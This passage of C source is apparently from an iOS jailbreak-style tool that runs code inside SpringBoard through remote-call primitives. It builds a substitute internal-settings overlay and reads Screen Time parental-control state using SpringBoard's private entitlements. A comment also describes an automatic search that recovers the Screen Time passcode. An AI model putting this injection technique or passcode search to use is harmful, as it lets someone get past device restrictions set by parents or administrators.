                ? r_msg2_main(settingsVC, "dismissButton", 0, 0, 0, 0) : 0;
            dismissInstalled = (readback == item);
            printf("[SBINTERNAL] diag: Done dismissButton installed=%d "
                   "item=0x%llx readback=0x%llx\n",
                   dismissInstalled ? 1 : 0,
                   (unsigned long long)item, (unsigned long long)readback);
        }
        if (r_is_objc_ptr(item)) r_msg2_main(item, "release", 0, 0, 0, 0);
    }

    bool glassUsed = false;
    uint64_t rootVC = settingsVC;
    uint64_t container = 0;
    if (windowMode != 0) {
        container = sbis_make_chrome_container(settingsVC, frame, window,
                                               &glassUsed);
        if (r_is_objc_ptr(container)) {
            rootVC = container;
        } else {
            printf("[SBINTERNAL] diag: chrome container failed; "
                   "settings VC as root (announced)\n");
        }
    }
    if (windowMode == 0 && r_responds(settingsVC, "loadViewIfNeeded")) {
        // A VC reused after Windowed carries the chrome corner radius;
        // fresh Fullscreen has none.
        r_msg2_main(settingsVC, "loadViewIfNeeded", 0, 0, 0, 0);
        uint64_t v = r_responds(settingsVC, "view")
            ? r_msg2_main(settingsVC, "view", 0, 0, 0, 0) : 0;
        if (r_is_objc_ptr(v)) sbis_corner(v, 0.0);
    }
    r_msg2_main(window, "setRootViewController:", rootVC, 0, 0, 0);
    r_msg2_main(window, "makeKeyAndVisible", 0, 0, 0, 0);
    if (r_responds(settingsVC, "loadViewIfNeeded"))
        r_msg2_main(settingsVC, "loadViewIfNeeded", 0, 0, 0, 0);
    uint64_t settingsView = r_responds(settingsVC, "view")
        ? r_msg2_main(settingsVC, "view", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(settingsView) && r_responds(settingsView, "layoutIfNeeded"))
        r_msg2_main(settingsView, "layoutIfNeeded", 0, 0, 0, 0);

    // Diagnostics only (no forcing), plus one announced rescue: rows
    // exist but nothing drew after a real layout.
    bool rescue = false;
    {
        uint64_t stack = r_responds(settingsVC, "viewControllers")
            ? r_msg2_main(settingsVC, "viewControllers", 0, 0, 0, 0) : 0;
        uint64_t stackCount = sbis_count_of(stack, "count");
        uint64_t top = r_responds(settingsVC, "topViewController")
            ? r_msg2_main(settingsVC, "topViewController", 0, 0, 0, 0) : 0;
        char topClass[128];
        sbis_class_name(top, topClass, sizeof(topClass));
        uint64_t topView = r_is_objc_ptr(top) && r_responds(top, "view")
            ? r_msg2_main(top, "view", 0, 0, 0, 0) : 0;
        uint64_t table = r_is_objc_ptr(top) && r_responds(top, "tableView")
            ? r_msg2_main(top, "tableView", 0, 0, 0, 0) : 0;
        uint64_t dsSections = 0, dsRows0 = 0;
        if (r_is_objc_ptr(top) &&
            r_responds(top, "numberOfSectionsInTableView:"))
            dsSections = r_msg2_main(top, "numberOfSectionsInTableView:",
                                     table, 0, 0, 0);
        if (r_is_objc_ptr(top) && dsSections > 0 &&
            r_responds(top, "tableView:numberOfRowsInSection:"))
            dsRows0 = r_msg2_main(top, "tableView:numberOfRowsInSection:",
                                  table, 0, 0, 0);
        SBISRect tableFrame = {0, 0, 0, 0};
        if (r_is_objc_ptr(table) && r_responds(table, "frame"))
            r_msg2_main_struct_ret(table, "frame", &tableFrame,
                                   sizeof(tableFrame),
                                   NULL, 0, NULL, 0, NULL, 0, NULL, 0);
        uint64_t visible = r_is_objc_ptr(table) &&
                           r_responds(table, "visibleCells")
            ? r_msg2_main(table, "visibleCells", 0, 0, 0, 0) : 0;
        uint64_t visibleCount = sbis_count_of(visible, "count");
        if (r_is_objc_ptr(table) && dsRows0 > 0 && visibleCount == 0 &&
            r_is_objc_ptr(topView)) {
            SBISRect tvBounds = {0, 0, 0, 0};
            if (r_responds(topView, "bounds"))
                r_msg2_main_struct_ret(topView, "bounds", &tvBounds,
                                       sizeof(tvBounds),
                                       NULL, 0, NULL, 0, NULL, 0, NULL, 0);
            if (tvBounds.w > 0 && tvBounds.h > 0) {
                printf("[SBINTERNAL] diag: rows>0 but visibleCells=0; "
                       "rescue table frame to topView bounds (announced)\n");
                sbis_set_rect(table, "setFrame:", tvBounds);
                if (r_responds(table, "reloadData"))
                    r_msg2_main(table, "reloadData", 0, 0, 0, 0);
                if (r_responds(table, "layoutIfNeeded"))
                    r_msg2_main(table, "layoutIfNeeded", 0, 0, 0, 0);
                visible = r_responds(table, "visibleCells")
                    ? r_msg2_main(table, "visibleCells", 0, 0, 0, 0) : 0;
                visibleCount = sbis_count_of(visible, "count");
                rescue = true;
            }
        }
        char titleBuf[128] = {0};
        uint64_t titleObj = r_is_objc_ptr(top) && r_responds(top, "title")
            ? r_msg2_main(top, "title", 0, 0, 0, 0) : 0;
        if (r_is_objc_ptr(titleObj))
            r_read_nsstring(titleObj, titleBuf, sizeof(titleBuf));
        printf("[SBINTERNAL] diag: verdict mode=%ld cacheHit=%d "
               "foundationModule=%d dsSections=%llu dsRows0=%llu "
               "visibleCells=%llu topVCClass=%s title=%s navStack=%llu "
               "tableFrame=%.0f,%.0f %.0fx%.0f dismiss=%d glass=%d "
               "rescue=%d windowScene=%d\n",
               windowMode, cacheHit ? 1 : 0,
               r_is_objc_ptr(foundationModule) ? 1 : 0,
               (unsigned long long)dsSections,
               (unsigned long long)dsRows0,
               (unsigned long long)visibleCount, topClass, titleBuf,
               (unsigned long long)stackCount,
               tableFrame.x, tableFrame.y, tableFrame.w, tableFrame.h,
               dismissInstalled ? 1 : 0, glassUsed ? 1 : 0,
               rescue ? 1 : 0, r_is_objc_ptr(windowScene) ? 1 : 0);
    }

    // Substitute notice: one small line at the screen bottom, touch
    // transparent, clear of the navigation bar and table content.
    {
        uint64_t labelCls = r_class("UILabel");
        uint64_t label = r_is_objc_ptr(labelCls)
            ? r_msg2_main(labelCls, "alloc", 0, 0, 0, 0) : 0;
        // Window subview coordinates: fullscreen bottom strip, or
        // the windowed chrome's bottom inset strip.
        SBISRect lf = {0, bounds.h - 30, bounds.w, 18};
        if (windowMode != 0) { lf.y = frame.h - 16; lf.w = frame.w; lf.h = 14; }
        label = r_is_objc_ptr(label)
            ? r_msg2_main_raw(label, "initWithFrame:", &lf, sizeof(lf),
                              NULL, 0, NULL, 0, NULL, 0) : 0;
        if (r_is_objc_ptr(label)) {
            uint64_t text = r_nsstr_retained(
                "Substitute overlay: prototyped daemon unavailable");
            if (r_is_objc_ptr(text)) {
                r_msg2_main(label, "setText:", text, 0, 0, 0);
                r_msg2(text, "release", 0, 0, 0, 0);
            }
            if (r_responds(label, "setTextAlignment:"))
                r_msg2_main(label, "setTextAlignment:", 1 /* center */, 0, 0, 0);
            uint64_t fontCls = r_class("UIFont");
            double fontSize = 11.0;
            uint64_t font = r_is_objc_ptr(fontCls)
                ? r_msg2_main_raw(fontCls, "systemFontOfSize:",
                                  &fontSize, sizeof(fontSize),
                                  NULL, 0, NULL, 0, NULL, 0) : 0;
            if (r_is_objc_ptr(font) && r_responds(label, "setFont:"))
                r_msg2_main(label, "setFont:", font, 0, 0, 0);
            uint64_t orange = sbis_color("systemOrangeColor");
            if (orange && r_responds(label, "setTextColor:"))
                r_msg2_main(label, "setTextColor:", orange, 0, 0, 0);
            if (r_responds(label, "setUserInteractionEnabled:"))
                r_msg2_main(label, "setUserInteractionEnabled:", 0, 0, 0, 0);
            if (r_responds(window, "addSubview:"))
                r_msg2_main(window, "addSubview:", label, 0, 0, 0);
            r_msg2_main(label, "release", 0, 0, 0, 0);
        }
    }
    if (!dismissInstalled) {
        // Guaranteed close fallback (announced): Done could not be
        // installed, so keep the old orange Close button.
        uint64_t buttonCls = r_class("UIButton");
        uint64_t button = r_is_objc_ptr(buttonCls)
            ? r_msg2_main(buttonCls, "buttonWithType:", 1, 0, 0, 0) : 0;
        if (r_is_objc_ptr(button)) {
            SBISRect bf = {16, 54, 88, 40};
            sbis_set_rect(button, "setFrame:", bf);
            uint64_t title = r_nsstr_retained("Close");
            if (r_is_objc_ptr(title)) {
                r_msg2_main(button, "setTitle:forState:", title, 0, 0, 0);
                r_msg2(title, "release", 0, 0, 0, 0);
            }
            uint64_t orange = sbis_color("systemOrangeColor");
            if (orange && r_responds(button, "setBackgroundColor:"))
                r_msg2_main(button, "setBackgroundColor:", orange, 0, 0, 0);
            uint64_t hideInv = sbis_noarg_invocation(window, "orderOut:");
            if (r_is_objc_ptr(hideInv) &&
                r_responds(button, "addTarget:action:forControlEvents:"))
                r_msg2_main(button, "addTarget:action:forControlEvents:",
                            hideInv, r_sel("invoke"), 1, 0);
            if (r_responds(window, "addSubview:"))
                r_msg2_main(window, "addSubview:", button, 0, 0, 0);
            printf("[SBINTERNAL] diag: Close fallback installed "
                   "(Done dismiss unavailable)\n");
        }
    }
    // Persist cache the daemon way: VC for Fullscreen/Windowed,
    // normalized frame for Windowed.
    if (cache && windowMode != 2 && !(domainClassName && domainClassName[0])) {
        sbis_dict_set(cache, "settingsVC", settingsVC);
        if (foundationDomainServer)
            sbis_dict_set(cache, "domainServer", foundationDomainServer);
        if (foundationEditingServer)
            sbis_dict_set(cache, "editingServer", foundationEditingServer);
        if (windowMode == 1 && bounds.w > 0 && bounds.h > 0) {
            const char *normKeys[4] = {"normX", "normY", "normW", "normH"};
            double normVals[4] = {frame.x / bounds.w, frame.y / bounds.h,
                                  frame.w / bounds.w, frame.h / bounds.h};
            uint64_t numCls = r_class("NSNumber");
            for (int i = 0; i < 4; i++) {
                uint64_t num = r_is_objc_ptr(numCls)
                    ? r_msg2_main_raw(numCls, "numberWithDouble:",
                                      &normVals[i], sizeof(double),
                                      NULL, 0, NULL, 0, NULL, 0) : 0;
                if (r_is_objc_ptr(num)) sbis_dict_set(cache, normKeys[i], num);
            }
        }
    }

    uint64_t dictCls = r_class("NSMutableDictionary");
    uint64_t state = r_is_objc_ptr(dictCls)
        ? r_msg2_main(dictCls, "dictionary", 0, 0, 0, 0) : 0;
    if (r_is_objc_ptr(state)) {
        uint64_t retained = r_msg2_main(state, "retain", 0, 0, 0, 0);
        if (r_is_objc_ptr(retained)) state = retained;
        sbis_dict_set(state, "window", window);
        sbis_dict_set(state, "settingsVC", settingsVC);
        if (r_is_objc_ptr(container))
            sbis_dict_set(state, "containerVC", container);
        // The daemon keeps domainServer/editingServer in Servers for
        // the UI's lifetime; retain ours the same way.
        if (r_is_objc_ptr(foundationDomainServer))
            sbis_dict_set(state, "domainServer", foundationDomainServer);
        if (r_is_objc_ptr(foundationEditingServer))
            sbis_dict_set(state, "editingServer", foundationEditingServer);
        sbis_assoc_set(app, "cyanideSBInternalSettingsState", state);
        r_msg2_main(state, "release", 0, 0, 0, 0);
    }
    r_msg2_main(window, "release", 0, 0, 0, 0);
    r_msg2_main(settingsVC, "release", 0, 0, 0, 0);
    log_user("[SBINTERNAL] SpringBoard internal settings shown via "
             "substitute overlay (%s).\n", source);
    return true;
}

// Screen Time settings + SB-internal block override. Facts from the
// 24A446 binaries (sweep/audit-screentime-functions.md and
// sweep/audit-screentime-settings.md):
//   - Settings are daemon-owned CoreData (ScreenTimeAgent /
//     ScreenTimeSettingsAgent), not preferences.
//   - STPrivateServiceClient -> com.apple.ScreenTimeAgent.private
//     (options 0x1000). ScreenTimeUI, linked into SpringBoard, uses
//     the same service for lockout passcode entry, so SpringBoard's
//     audit token is a stock client of it.
//   - ScreenTimeSettingsServiceClient -> ScreenTimeSettingsAgent
//     (new settings store) with synchronous verifyPIN:/setPasscode:/
//     clearPasscodeWithError:. SpringBoard.app holds both
//     com.apple.private.screen-time and
//     com.apple.private.screen-time-settings (24A446 entitlements
//     extracted and checked); failures still surface as NSError.
//   - Downtime schedule / App Limits / Communication Limits policy /
//     Content & Privacy detail values have no synchronous client API
//     in 24A446: they are STBlueprint CoreData writes (user managed
//     object required) or Swift UserSettings value-type saves. Those
//     are NOT faked here; the section opens the real Settings page
//     for them and says so.
// Passcodes are only ever held in caller memory for one call, never
// stored in defaults. The one deliberate exception is the explicit
// change/clear auto search below: its matched current passcode is
// returned to the caller for result display (and reported in the
// user log) because the user asked for the found number as the
// result. Wrong candidates are never logged.

static void st_set_error(char *out, size_t outLen, const char *text)
{
    if (!out || !outLen) return;
    snprintf(out, outLen, "%s", text ? text : "unknown error");
}

static uint64_t st_dlopen_core(void)
{
    uint64_t path = r_alloc_str(
        "/System/Library/PrivateFrameworks/ScreenTimeCore.framework/ScreenTimeCore");
    uint64_t handle = path
        ? r_dlsym_call(R_TIMEOUT, "dlopen", path, 2 /* RTLD_NOW */, 0, 0, 0, 0, 0, 0)
        : 0;
    if (path) r_free(path);
    printf("[SCREENTIME] diag: dlopen ScreenTimeCore handle=0x%llx\n",
           (unsigned long long)handle);
    return handle;
}

static uint64_t st_new_client(const char *className)
{
    uint64_t cls = r_class(className);
    if (!r_is_objc_ptr(cls)) {
        printf("[SCREENTIME] diag: class %s missing\n", className);
        return 0;
    }
    uint64_t obj = r_msg2_main(cls, "alloc", 0, 0, 0, 0);
    obj = r_is_objc_ptr(obj) ? r_msg2_main(obj, "init", 0, 0, 0, 0) : 0;
    printf("[SCREENTIME] diag: %s instance=0x%llx\n", className,
           (unsigned long long)obj);
    return r_is_objc_ptr(obj) ? obj : 0;
}

// NSError** slot in remote memory; caller frees with st_err_free.
static uint64_t st_err_slot(void)
{
    return r_dlsym_call(R_TIMEOUT, "calloc", 1, 8, 0, 0, 0, 0, 0, 0);
}

static bool st_err_read(uint64_t slot, char *out, size_t outLen)
{
    if (out && outLen) out[0] = '\0';
    uint64_t error = slot ? remote_read64(slot) : 0;
    if (!r_is_objc_ptr(error)) return false;
    // Domain + code first: classification must not depend on finding
    // digits inside a localized description string.
    char domain[96] = {0};
    long code = -1;
    if (r_responds(error, "domain")) {
        uint64_t d = r_msg2_main(error, "domain", 0, 0, 0, 0);
        if (r_is_objc_ptr(d)) r_read_nsstring(d, domain, sizeof(domain));
    }
    if (r_responds(error, "code"))
        code = (long)r_msg2_main(error, "code", 0, 0, 0, 0);
    char desc[192] = {0};
    if (r_responds(error, "description")) {
        uint64_t d = r_msg2_main(error, "description", 0, 0, 0, 0);
        if (r_is_objc_ptr(d)) r_read_nsstring(d, desc, sizeof(desc));
    }
    if (out && outLen)
        snprintf(out, outLen, "%s code=%ld %s",
                 domain[0] ? domain : "NSError", code, desc);
    return true;
}

static void st_err_free(uint64_t slot)
{
    if (slot) r_dlsym_call(R_TIMEOUT, "free", slot, 0, 0, 0, 0, 0, 0, 0);
}

// Synchronous BOOL method with one object/bool arg (or none when
// argCount==0) and a trailing NSError**. Returns -1 on missing
// selector / incomplete dispatch, else 0/1. Error text (if any) is
// copied to errorOut.
// 4097 = NSXPCConnectionInterrupted: the daemon dropped the
// connection (cold start, restart, or listener rejection). User
// measurement 2026-12-30 15:12 JST: several private-service reads
// failed 4097 while isRestrictionsPasscodeSet on the same client
// answered, so the service name / launchd registration / entitlement
// are right (all re-checked against 24A446) and the failure is
// per-connection, not "daemon absent". Reads retry on a fresh client;
// writes never retry (outcome would be unknown).
static bool st_is_interrupted(const char *errText)
{
    return errText && strstr(errText, "4097") != NULL;
}

static int st_call_bool_error_ex(uint64_t obj, const char *sel,
                                 uint64_t arg, bool hasArg,
                                 char *errorOut, size_t errorOutLen,
                                 bool errorIsUnknown)
{
    if (errorOut && errorOutLen) errorOut[0] = '\0';
    if (!r_is_objc_ptr(obj) || !r_responds(obj, sel)) {
        st_set_error(errorOut, errorOutLen, "selector unavailable");
        printf("[SCREENTIME] diag: %s unavailable\n", sel);
        return -1;
    }
    uint64_t slot = st_err_slot();
    uint64_t ret = hasArg
        ? r_msg2_main(obj, sel, arg, slot, 0, 0)
        : r_msg2_main(obj, sel, slot, 0, 0, 0);
    bool completed = r_last_main_ok();
    char errText[256] = {0};
    bool hasError = st_err_read(slot, errText, sizeof(errText));
    st_err_free(slot);
    printf("[SCREENTIME] diag: %s ret=%llu completed=%d error=%s\n", sel,
           (unsigned long long)(ret & 1), completed,
           hasError ? errText : "(none)");
    if (!completed) {
        st_set_error(errorOut, errorOutLen,
                     "dispatch did not complete; outcome unknown");
        return -1;
    }
    if (hasError && errorOut && errorOutLen)
        snprintf(errorOut, errorOutLen, "%s%s", errText,
                 st_is_interrupted(errText)
                     ? " (XPC interrupted; daemon may have restarted - "
                       "read current values before retrying)"
                     : "");
    // An error means the value is unknown, not 0. Returning the raw
    // 0 here made failed reads look like real "no" values in the
    // verdict (2026-12-30 measurement). verifyPIN is the one caller
    // that needs the raw 0 (wrong PIN may also set an error); it
    // maps 4097 to unknown itself.
    if (hasError && errorIsUnknown) return -1;
    return (ret & 1) ? 1 : 0;
}

static int st_call_bool_error(uint64_t obj, const char *sel,
                              uint64_t arg, bool hasArg,
                              char *errorOut, size_t errorOutLen)
{
    return st_call_bool_error_ex(obj, sel, arg, hasArg, errorOut,
                                 errorOutLen, true);
}

// Synchronous object-returning method with trailing NSError**.
// Returns the object (not retained) or 0.
static uint64_t st_call_obj_error(uint64_t obj, const char *sel,
                                  char *errorOut, size_t errorOutLen)
{
    if (errorOut && errorOutLen) errorOut[0] = '\0';
    if (!r_is_objc_ptr(obj) || !r_responds(obj, sel)) {
        st_set_error(errorOut, errorOutLen, "selector unavailable");
        return 0;
    }
    uint64_t slot = st_err_slot();
    uint64_t ret = r_msg2_main(obj, sel, slot, 0, 0, 0);
    bool completed = r_last_main_ok();
    char errText[256] = {0};
    bool hasError = st_err_read(slot, errText, sizeof(errText));
    st_err_free(slot);
    printf("[SCREENTIME] diag: %s ret=0x%llx completed=%d error=%s\n", sel,
           (unsigned long long)ret, completed,
           hasError ? errText : "(none)");
    if (!completed || hasError) {
        st_set_error(errorOut, errorOutLen,
                     hasError ? errText : "dispatch did not complete");
        return 0;
    }
    return r_is_objc_ptr(ret) ? ret : 0;
}

static int st_number_bool(uint64_t number)
{
    if (!r_is_objc_ptr(number) || !r_responds(number, "boolValue")) return -1;
    return (r_msg2_main(number, "boolValue", 0, 0, 0, 0) & 1) ? 1 : 0;
}

static long st_long_property(uint64_t obj, const char *sel)
{
    if (!r_is_objc_ptr(obj) || !r_responds(obj, sel)) return -999;
    return (long)(int64_t)r_msg2_main(obj, sel, 0, 0, 0, 0);
}

static int st_bool_property(uint64_t obj, const char *sel)
{
    long v = st_long_property(obj, sel);
    return v == -999 ? -1 : (v ? 1 : 0);
}

static const char *st_yn(int v) { return v < 0 ? "unknown" : (v ? "yes" : "no"); }

// Read-only retry on 4097 with a FRESH client each attempt (an
// interrupted NSXPCConnection may stay poisoned; a new
// STPrivateServiceClient builds a new connection in init, confirmed
// in the 24A446 binary). Bounded: 3 attempts, 300ms apart. Writes do
// not use these helpers.
static int st_read_bool_retry(const char *className, const char *sel,
                              char *errorOut, size_t errorOutLen)
{
    int ret = -1;
    for (int attempt = 1; attempt <= 3; attempt++) {
        uint64_t client = st_new_client(className);
        if (!client) return -1;
        ret = st_call_bool_error(client, sel, 0, false,
                                 errorOut, errorOutLen);
        if (ret >= 0 || !st_is_interrupted(errorOut) || attempt == 3)
            return ret;
        printf("[SCREENTIME] diag: %s interrupted (4097), retry %d/3 "
               "on a fresh %s\n", sel, attempt + 1, className);
        usleep(300000);
    }
    return ret;
}

// Object read with the same retry. *answered is true when the daemon
// replied without error, even if the reply object is nil (nil
// NSNumber = value not configured, which is an answer, not a
// failure - appAndWebsiteActivityEnabledWithError: on 2026-12-30).
static uint64_t st_read_obj_retry(const char *className, const char *sel,
                                  bool startSettingsClient,
                                  bool *answered,
                                  char *errorOut, size_t errorOutLen)
{
    if (answered) *answered = false;
    for (int attempt = 1; attempt <= 3; attempt++) {
        uint64_t client = st_new_client(className);
        if (!client) return 0;
        if (startSettingsClient && r_responds(client, "startSynchronously"))
            r_msg2_main(client, "startSynchronously", 0, 0, 0, 0);
        char err[256] = {0};
        uint64_t ret = st_call_obj_error(client, sel, err, sizeof(err));
        if (!err[0]) {
            if (answered) *answered = true;
            if (errorOut && errorOutLen) errorOut[0] = '\0';
            return ret;
        }
        if (errorOut && errorOutLen)
            snprintf(errorOut, errorOutLen, "%s", err);
        if (!st_is_interrupted(err) || attempt == 3) return 0;
        printf("[SCREENTIME] diag: %s interrupted (4097), retry %d/3 "
               "on a fresh %s\n", sel, attempt + 1, className);
        usleep(300000);
    }
    return 0;
}

static void st_coredata_probe_log(void);

bool sb_screentime_read_state_in_session(ScreenTimeSettingsState *out)
{
    if (!out) return false;
    memset(out, 0, sizeof(*out));
    // Dynamic store-location resolution (once per process):
    // logs the ScreenTimeSettings store path/magic/schema.
    st_coredata_probe_log();
    out->enabled = out->passcodeSet = out->needsPasscode = -1;
    out->appWebsiteActivity = out->newPasscodeConfigured = -1;
    out->communicationSafety = out->contentPrivacy = -1;
    out->communicationPolicy = out->communicationWhileLimited = -999;
    out->shareAcrossDevices = -999;

    st_dlopen_core();
    char err[256] = {0};
    // Private-service reads, each retried on 4097 with a fresh client.
    // Partial success is a result, not a failure: ok/known below count
    // answered items out of 10, unknowns stay unknown.
    bool enabledAnswered = false;
    uint64_t enabledNum = st_read_obj_retry(
        "STPrivateServiceClient",
        "isScreenTimeEnabledForLocalUserWithError:", false,
        &enabledAnswered, err, sizeof(err));
    out->enabled = st_number_bool(enabledNum);
    if (out->enabled < 0 && err[0])
        st_set_error(out->error, sizeof(out->error), err);
    if (out->enabled < 0) {
        // Alternate route in the same framework: STManagementState's
        // migrated-state read. Different selector, same daemon-owned
        // truth; labelled in diag, never silently substituted.
        char aerr[256] = {0};
        int alt = st_read_bool_retry(
            "STManagementState", "newScreenTimeEnabledAndMigratedWithError:",
            aerr, sizeof(aerr));
        printf("[SCREENTIME] diag: alternate enabled read "
               "newScreenTimeEnabledAndMigrated=%d error=%s\n",
               alt, aerr[0] ? aerr : "(none)");
        if (alt >= 0) {
            out->enabled = alt;
            out->error[0] = '\0';
        }
    }
    out->passcodeSet = st_read_bool_retry(
        "STPrivateServiceClient", "isRestrictionsPasscodeSetWithError:",
        err, sizeof(err));
    out->needsPasscode = st_read_bool_retry(
        "STPrivateServiceClient", "needsToSetRestrictionsPasscodeWithError:",
        err, sizeof(err));
    // DSID nil = local user attempt; failure leaves unknown. Retried
    // on 4097 with a fresh client like the other private reads.
    for (int attempt = 1; attempt <= 3; attempt++) {
        uint64_t priv = st_new_client("STPrivateServiceClient");
        if (!priv || !r_responds(priv, "isContentPrivacyEnabledForDSID:error:"))
            break;
        uint64_t slot = st_err_slot();
        uint64_t ret = r_msg2_main(
            priv, "isContentPrivacyEnabledForDSID:error:", 0, slot, 0, 0);
        char e2[256] = {0};
        bool hasError = st_err_read(slot, e2, sizeof(e2));
        st_err_free(slot);
        printf("[SCREENTIME] diag: isContentPrivacyEnabled(local) "
               "ret=%llu error=%s\n",
               (unsigned long long)(ret & 1),
               hasError ? e2 : "(none)");
        if (!hasError && r_last_main_ok()) {
            out->contentPrivacy = (ret & 1) ? 1 : 0;
            break;
        }
        if (!st_is_interrupted(e2) || attempt == 3) break;
        printf("[SCREENTIME] diag: isContentPrivacyEnabled interrupted "
               "(4097), retry %d/3 on a fresh client\n", attempt + 1);
        usleep(300000);
    }
    {
        bool policiesAnswered = false;
        uint64_t policies = st_read_obj_retry(
            "STPrivateServiceClient", "communicationPoliciesWithError:",
            false, &policiesAnswered, err, sizeof(err));
        if (policies && r_responds(policies, "description")) {
            char desc[256] = {0};
            uint64_t d = r_msg2_main(policies, "description", 0, 0, 0, 0);
            if (r_is_objc_ptr(d)) r_read_nsstring(d, desc, sizeof(desc));
            printf("[SCREENTIME] diag: communicationPolicies=%s\n", desc);
        }
    }

    // New settings service. Properties are Swift computed values over
    // the fetched settings; if the service did not answer, they are
    // defaults (0), not values, so they are only trusted when the
    // appAndWebsiteActivity read was answered (nil reply counts: it
    // means "not configured", as measured 2026-12-30).
    bool activityAnswered = false;
    uint64_t activity = st_read_obj_retry(
        "ScreenTimeSettingsServiceClient",
        "appAndWebsiteActivityEnabledWithError:", true,
        &activityAnswered, err, sizeof(err));
    out->appWebsiteActivity = st_number_bool(activity);
    if (activityAnswered) {
        uint64_t settings = st_new_client("ScreenTimeSettingsServiceClient");
        if (settings) {
            if (r_responds(settings, "startSynchronously"))
                r_msg2_main(settings, "startSynchronously", 0, 0, 0, 0);
            out->newPasscodeConfigured =
                st_bool_property(settings, "isPasscodeConfigured");
            out->communicationPolicy =
                st_long_property(settings, "communicationPolicy");
            out->communicationWhileLimited =
                st_long_property(settings, "communicationPolicyWhileLimited");
            out->shareAcrossDevices =
                st_long_property(settings, "shareAcrossDevices");
            out->communicationSafety =
                st_bool_property(settings, "communicationSafetyEnabled");
            printf("[SCREENTIME] diag: settings client "
                   "userHasMigrated=%d userIsManaged=%d "
                   "userManagement=%ld\n",
                   st_bool_property(settings, "userHasMigrated"),
                   st_bool_property(settings, "userIsManaged"),
                   st_long_property(settings, "userManagement"));
        }
    } else if (err[0] && !out->error[0]) {
        st_set_error(out->error, sizeof(out->error), err);
    }

    // Detail read (2026-12-30 re-verification): Content & Privacy
    // detail values ARE synchronously readable via
    // STManagementState restrictionsForUserDSID:error: (STRestrictions,
    // 20 properties in 24A446); Downtime on/off via STDowntimeClient
    // isDowntimeEnabledForUserID: (userID form unverified, nil tried
    // and the outcome reported, never guessed). Writes for these
    // remain without a synchronous client API (see audit).
    {
        char derr[256] = {0};
        uint64_t restr = 0;
        for (int attempt = 1; attempt <= 3; attempt++) {
            uint64_t mgmt = st_new_client("STManagementState");
            if (!mgmt ||
                !r_responds(mgmt, "restrictionsForUserDSID:error:"))
                break;
            uint64_t slot = st_err_slot();
            restr = r_msg2_main(mgmt, "restrictionsForUserDSID:error:",
                                0, slot, 0, 0);
            bool hasError = st_err_read(slot, derr, sizeof(derr));
            st_err_free(slot);
            printf("[SCREENTIME] diag: restrictionsForUserDSID(local) "
                   "ret=0x%llx completed=%d error=%s\n",
                   (unsigned long long)restr, r_last_main_ok(),
                   hasError ? derr : "(none)");
            if (!hasError && r_last_main_ok()) break;
            restr = 0;
            if (!st_is_interrupted(derr) || attempt == 3) break;
            printf("[SCREENTIME] diag: restrictions interrupted (4097), "
                   "retry %d/3 on a fresh client\n", attempt + 1);
            usleep(300000);
        }
        long downtime = -999;
        uint64_t dtc = st_new_client("STDowntimeClient");
        if (dtc && r_responds(dtc, "isDowntimeEnabledForUserID:")) {
            uint64_t ret = r_msg2_main(dtc, "isDowntimeEnabledForUserID:",
                                       0, 0, 0, 0);
            if (r_last_main_ok()) downtime = (ret & 1) ? 1 : 0;
            printf("[SCREENTIME] diag: isDowntimeEnabledForUserID(nil) "
                   "ret=%llu completed=%d\n",
                   (unsigned long long)(ret & 1), r_last_main_ok());
        }
        if (r_is_objc_ptr(restr)) {
            snprintf(out->detail, sizeof(out->detail),
                "Downtime active: %s. Content & Privacy detail: "
                "enabled=%s installApps=%ld deleteApps=%ld "
                "inAppPurchases=%ld musicVideos=%ld musicProfiles=%ld "
                "explicitBooks=%ld explicitMedia=%ld webFilterState=%llu "
                "avatarNickname=%ld privateMessaging=%ld "
                "profilePrivacy=%ld webSearchSiri=%ld "
                "explicitLanguageSiri=%ld externalIntelligence=%ld "
                "writingTools=%ld imageCreation=%ld. "
                "(Enum meanings unverified; raw daemon values.)",
                downtime == -999 ? "unknown" : st_yn((int)downtime),
                st_yn(st_bool_property(restr, "isEnabled")),
                st_long_property(restr, "allowInstallingApps"),
                st_long_property(restr, "allowDeletingApps"),
                st_long_property(restr, "allowInAppPurchases"),
                st_long_property(restr, "allowMusicVideos"),
                st_long_property(restr, "allowMusicProfiles"),
                st_long_property(restr, "allowExplicitBooks"),
                st_long_property(restr, "allowExplicitMediaContent"),
                (unsigned long long)st_long_property(restr,
                                                     "webFilterState"),
                st_long_property(restr, "allowAvatarAndNicknameChanges"),
                st_long_property(restr, "allowPrivateMessaging"),
                st_long_property(restr, "allowProfilePrivacyChanges"),
                st_long_property(restr, "allowWebContentSearchInSiri"),
                st_long_property(restr, "allowExplicitLanguageInSiri"),
                st_long_property(restr,
                                 "allowExternalIntelligenceIntegrations"),
                st_long_property(restr, "allowWritingTools"),
                st_long_property(restr, "allowImageCreation"));
        } else {
            snprintf(out->detail, sizeof(out->detail),
                "Downtime active: %s. Content & Privacy detail: "
                "unreadable (%s).",
                downtime == -999 ? "unknown" : st_yn((int)downtime),
                derr[0] ? derr : "restrictions object unavailable");
        }
        printf("[SCREENTIME] diag detail: %s\n", out->detail);
    }

    // Denominator: 10 values. appWebsite nil-but-answered counts as
    // answered (not configured); its field stays -1 = unknown value.
    int known = (out->enabled >= 0) + (out->passcodeSet >= 0) +
                (out->needsPasscode >= 0) + (activityAnswered ? 1 : 0) +
                (out->newPasscodeConfigured >= 0) +
                (out->communicationPolicy != -999) +
                (out->communicationWhileLimited != -999) +
                (out->shareAcrossDevices != -999) +
                (out->communicationSafety >= 0) +
                (out->contentPrivacy >= 0);
    out->ok = known > 0;
    snprintf(out->summary, sizeof(out->summary),
             "Screen Time (%d/10 values read): %s. Passcode set: %s. "
             "Needs passcode: %s. "
             "App & Website Activity: %s. Content & Privacy: %s. "
             "Communication policy: %ld (while limited: %ld). "
             "Share across devices: %ld. Communication safety: %s.%s%s",
             known,
             st_yn(out->enabled), st_yn(out->passcodeSet),
             st_yn(out->needsPasscode),
             activityAnswered && out->appWebsiteActivity < 0
                 ? "not configured"
                 : st_yn(out->appWebsiteActivity),
             st_yn(out->contentPrivacy), out->communicationPolicy,
             out->communicationWhileLimited, out->shareAcrossDevices,
             st_yn(out->communicationSafety),
             out->error[0] ? " Error: " : "",
             out->error[0] ? out->error : "");
    printf("[SCREENTIME] diag verdict: ok=%d known=%d/10 enabled=%d "
           "passcodeSet=%d "
           "needsPasscode=%d appWebsite=%d appWebsiteAnswered=%d "
           "newPasscode=%d commPolicy=%ld "
           "commLimited=%ld share=%ld commSafety=%d contentPrivacy=%d\n",
           out->ok, known, out->enabled, out->passcodeSet,
           out->needsPasscode,
